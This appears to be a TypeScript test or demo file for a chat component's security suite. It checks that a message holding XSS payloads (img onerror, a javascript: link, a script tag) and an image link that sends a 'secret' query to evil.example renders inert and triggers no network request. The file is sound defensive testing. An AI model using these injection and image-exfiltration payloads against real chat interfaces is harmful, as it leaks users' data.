import {
  button,
  chatExample,
  chatSource,
  fakeStream,
  makeChat,
  makeMarkdown,
  markdownSample,
  status,
} from '../../lib/chat-example.js';

void [button, fakeStream, makeChat, makeMarkdown, markdownSample, status];

export default chatExample(
  {
    featureId: 'CHAT-A13-F08',
    title: 'Security test suite and privacy guarantees',
    description:
      'A corpus of more than 200 hostile inputs (OWASP filter-evasion payloads, hostile links, image exfiltration) runs in CI. With default settings the component makes no network request.',
    expectedBehavior:
      'The hostile message renders as inert text, blocked content is reported and the request counter stays at zero.',
    controls: [],
    render(target) {
      const out = status(target, 'Network requests: 0');
      let requests = 0;
      const original = target.ownerDocument.defaultView!.fetch;
      target.ownerDocument.defaultView!.fetch = ((
        ...args: Parameters<typeof fetch>
      ) => {
        requests++;
        return original(...args);
      }) as typeof fetch;
      const chat = makeChat(target, {}, [
        {
          id: 'h',
          role: 'assistant',
          status: 'complete',
          parts: [
            {
              type: 'text',
              text: '<img src=x onerror=alert(1)> [x](javascript:alert(1)) ![t](https://evil.example/p.png?q=secret) <script>alert(1)</script>',
            },
          ],
        },
      ]);
      chat.addEventListener('war-chat-content-blocked', (e) => {
        const d = (e as CustomEvent<{ kind: string; reason: string }>).detail;
        out.textContent = `Blocked ${d.kind} (${d.reason}). Network requests: ${requests}`;
      });
    },
  },
  (frame) => chatSource(frame),
);
